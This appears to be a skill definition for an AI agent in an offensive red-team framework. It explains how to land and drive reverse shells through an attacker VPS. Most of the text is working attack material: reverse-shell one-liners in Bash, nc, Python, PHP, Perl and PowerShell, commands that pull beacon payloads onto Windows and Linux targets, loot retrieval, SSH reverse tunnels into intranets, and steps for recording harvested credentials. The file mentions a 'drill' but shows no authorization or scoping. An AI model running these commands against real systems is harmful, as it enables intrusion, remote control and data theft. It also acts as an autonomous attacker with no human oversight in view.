---
name: vps-reverse-shell
description: "Landing and relaying reverse shells through your own VPS (<VPS_IP>, SSH private-key login): listening on ports 9000-9999, driving non-interactive sessions, payload delivery, and reverse tunnels"
whenToUse: When the target cannot connect back locally, when a public fixed listening port is needed, when an always-online jump host is needed, or when the agent must send commands into a reverse shell itself
role: exploit
enabled: true
---

# VPS Relay and Reverse Shells (<VPS_IP>)

Your own public VPS serves as the **reverse-shell landing point + payload delivery point + intranet relay jump host**. The target only needs internet access;
send the shell to ports 9000-9999 on the VPS, and the agent sends commands **non-interactively** and reads the output back through tmux sessions.

## When to Use It / When Not To

| Scenario | Choice |
| --- | --- |
| The target can reach this machine directly (same subnet, public IP) | Listen locally; the VPS is **not needed** |
| The target can only egress, and this machine is behind NAT | ✅ Use the VPS; this is the main scenario |
| The target is a cloud host/container with restricted egress but port 80/443 works | ✅ Use VPS ports 9000-9999 (if restricted, fall back to 443/80-class ports; see Troubleshooting) |
| You only need to run one command and get a result | Prefer the HTTP channel of a web vulnerability/RCE; it is quieter and more stable than a reverse shell |

## Assets and Credentials

```
Host    : <VPS_IP> (Tencent Cloud, Ubuntu 24.04, 2C2G, hostname <VPS hostname>)
User    : ubuntu (sudo without password)
Key     : ~/.dsh/redteam/toolkit/vps/id_rsa          ← mode 600, never copy it into the repo/chat
Ports   : 9000-9999                                   ← the cloud security group opens only this range
Tool    : ~/.dsh/redteam/toolkit/vps/vps.sh
```

**Key discipline**: the private key lives only at the path above. Never write the key's contents into skill files, reports, the repository, or conversations.

Long-term occupied ports: **9001 / 9007 / 9009 (plus temporary services such as 9008)**, along with tmux sessions `cap / sh / up / www`.
**These are not part of this drill. Never kill or overwrite them.**

## Quick Start

```bash
VPS=~/.dsh/redteam/toolkit/vps/vps.sh

$VPS status                 # VPS status, free ports, current sessions
$VPS listen                 # Pick a free port automatically and start listening ($VPS listen 9000 also works)
# → Once you have the port, run the reverse command through the target's vulnerability (see the next section)
$VPS send 9000 'id; uname -a'      # Send a command once the target connects back
$VPS read 9000 60                  # Read the output
$VPS kill 9000                     # Always clean up when done
```

`listen` uses tmux + rlwrap + an **automatic re-listen loop**: when a connection drops it listens again, which suits repeated triggers.

## Tool Usage (vps.sh)

| Subcommand | Purpose |
| --- | --- |
| `status` | VPS identity, system, tool readiness, 9000-9999 occupancy, tmux sessions |
| `port` | Return a free port inside 9000-9999 |
| `listen [port]` | Start a persistent listener (auto-selects a port when omitted) and print the target-side command template |
| `sessions` | List tmux sessions on the VPS |
| `send <port> '<cmd>'` | **Send a command into an established reverse shell** (the agent's main use) |
| `read <port> [lines]` | Read the latest output of that session (default 200 lines) |
| `watch <port>` | Continuously refresh the output (for humans) |
| `attach <port>` | Hand the session to local tmux (for humans; detach with `Ctrl-B D`) |
| `kill <port>` | Stop the listener + clean up the session + release the port |
| `serve [port] [dir]` | Start an HTTP service on the VPS so the target can pull payloads (default 9008) |
| `push <local> [remote]` | Upload a file to the VPS |
| `get <remote> [local]` | Retrieve a file from the VPS (recover target artifacts) |
| `sh '<cmd>'` | Run an arbitrary command directly on the VPS |

Environment variables can override: `VPS_HOST`, `VPS_KEY`.

## Target-Side Reverse Payloads (use the port you are listening on)

```bash
# Bash (most common)
bash -c 'bash -i >& /dev/tcp/<VPS_IP>/9000 0>&1'
bash -c 'exec bash -i &>/dev/tcp/<VPS_IP>/9000 <&1'

# nc variants (versions that support -e)
nc <VPS_IP> 9000 -e /bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <VPS_IP> 9000 > /tmp/f

# Python (fallback when nc is missing; python2/3 compatible)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<VPS_IP>",9000));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/bash","-i"])'

# PHP (commonly used after a web-side getshell)
php -r '$s=fsockopen("<VPS_IP>",9000);exec("/bin/bash -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="<VPS_IP>";$p=9000;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# Windows PowerShell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<VPS_IP>',9000);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
```

**URL encoding**: when sending through a web vulnerability (command injection/RCE), URL-encode the whole payload before passing it as a parameter, so that `&` and `>` are not truncated.

## Session Upgrade and Stabilization

A shell obtained through plain `nc` has no TTY: `sudo` is unusable, and `su`, `vi`, and `top` misbehave. Upgrade it:

```bash
# Run on the target (python3 is the most commonly installed)
python3 -c 'import pty;pty.spawn("/bin/bash")'
# or
script -qc /bin/bash /dev/null
```

```bash
# Local side (after attaching) to make Ctrl-C/arrow keys work
# In the reverse shell, in order: Ctrl-Z
stty raw -echo; fg
# Press Enter twice, then
export TERM=xterm; export SHELL=/bin/bash; stty rows 40 cols 160
```

**A more stable approach: full-TTY listening with socat** (socat is installed on the VPS):

```bash
$VPS sh "tmux new-session -d -s rt-pty -t '' 'socat file:\`tty\`,raw,echo=0 tcp-listen:9000,reuseaddr'"
# Target side
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<VPS_IP>:9000
```

Automatic reconnect after a drop (target-side loop):

```bash
while true; do bash -c 'bash -i >& /dev/tcp/<VPS_IP>/9000 0>&1'; sleep 10; done &
```

## Payload Delivery (using the VPS as a file relay)

```bash
$VPS serve 9100 ~/rt/payloads        # Start an HTTP service on the VPS
$VPS push ./suo5 /home/ubuntu/rt/payloads/
# Target side (Linux)
curl -O http://<VPS_IP>:9100/suo5  or  wget http://<VPS_IP>:9100/suo5
# Target side (Windows)
certutil -urlcache -split -f http://<VPS_IP>:9100/beacon.exe C:\Windows\Temp\a.exe
powershell -c "iwr http://<VPS_IP>:9100/beacon.exe -OutFile C:\Windows\Temp\a.exe"
```

**Recovering loot**: `$VPS get /home/ubuntu/rt/loot/dump.zip ~/.dsh/redteam/engagements/<engagement>/runs/`

## Reverse Tunnels and Relaying

When the target is on an intranet and unreachable from this machine, use the VPS as a jump host:

```bash
# Reverse tunnel: VPS:9200 → target intranet 10.0.0.5:8080 (run on the target)
ssh -R 9200:10.0.0.5:8080 -N -f -o StrictHostKeyChecking=no -i <key on target> ubuntu@<VPS_IP>
# Then reach it locally through the VPS: ssh -L 8080:127.0.0.1:9200 ubuntu@<VPS_IP>

# socat port forwarding (on the VPS)
$VPS sh "tmux new-session -d -s fwd-9200 'socat TCP-LISTEN:9200,reuseaddr,fork TCP:10.0.0.5:8080'"
```

For WebShell scenarios, combine with skill `suo5-tunnel`: put the suo5 client locally, upload the server to the target, and route the tunnel exit through the VPS for stability.

## Discipline (must follow)

1. **Port discipline**: use only 9000-9999. Before opening a listener, confirm the port is free with `$VPS port` or `$VPS status`; **never occupy or kill 9001, 9007, 9009 or the `cap/sh/up/www` sessions**.
2. **Always run `$VPS kill <port>` when done**; never leave a bare listener behind (it wastes resources and leaves traces).
3. **Credentials go to the database, never onto the VPS**: record passwords/hashes harvested from the target in the local asset DB with `redteam_credential_add` (plaintext in `secret_value`), and keep artifacts in local `runs/`; **never write credentials into the VPS home directory**.
4. **The VPS IP is visible to the target**: it belongs to this drill's infrastructure, so leave no personal information beyond it on the target.
5. **Store recording**: log every shell obtained with `redteam_access_add` (host/account/method/privilege/session reference), every credential with `redteam_credential_add`, and archive attack scripts with `redteam_attack_file_add`.
6. **Every command sent with `send` must yield evidence from the `read` output**. Redirect important output to a file first and recover it with `get`, so it is not lost when the tmux scrollback buffer rolls over.

## Troubleshooting

| Symptom | Fix |
| --- | --- |
| Target cannot connect back | First confirm the listener really exists: `$VPS sessions` + `$VPS sh "ss -ltnp \| grep <port>"`; then confirm the target's egress (running `curl -s http://<VPS_IP>:<port>` on the target returning a connection success means the port is reachable) |
| Port outside the range / port change | The cloud security group opens only 9000-9999; anything outside the range always fails |
| Repeated disconnects | Add a `while true` reconnect loop on the target, or use the socat full-TTY approach |
| Response but the command does not run | The payload was truncated in the URL (`&`/`>`); URL-encode the whole thing |
| Garbled characters | `export LANG=C.UTF-8` on the target, or set tmux before reading with `tmux set -t rt-<port> utf8 on` |
| No TTY, `sudo` errors | Upgrade to a PTY (see above) |
| A local probe reports every port as "connected" | The local gateway returns SYN-ACK for arbitrary ports; **local `nc -z` cannot determine VPS port reachability**; verify from an external node or from the target itself |

## Relationship to Other Skills

- `suo5-tunnel`: WebShell → SOCKS5 tunnel, with the exit routed through this VPS
- `webshell-toolkit`: Behinder/Godzilla/AntSword, for managing a WebShell after obtaining one
- `cn-proxy-pool`: stack proxies when a domestic egress IP is needed (never change local network settings)
- `active-scan` / `fofa-recon`: continue mapping assets once the intranet is reachable
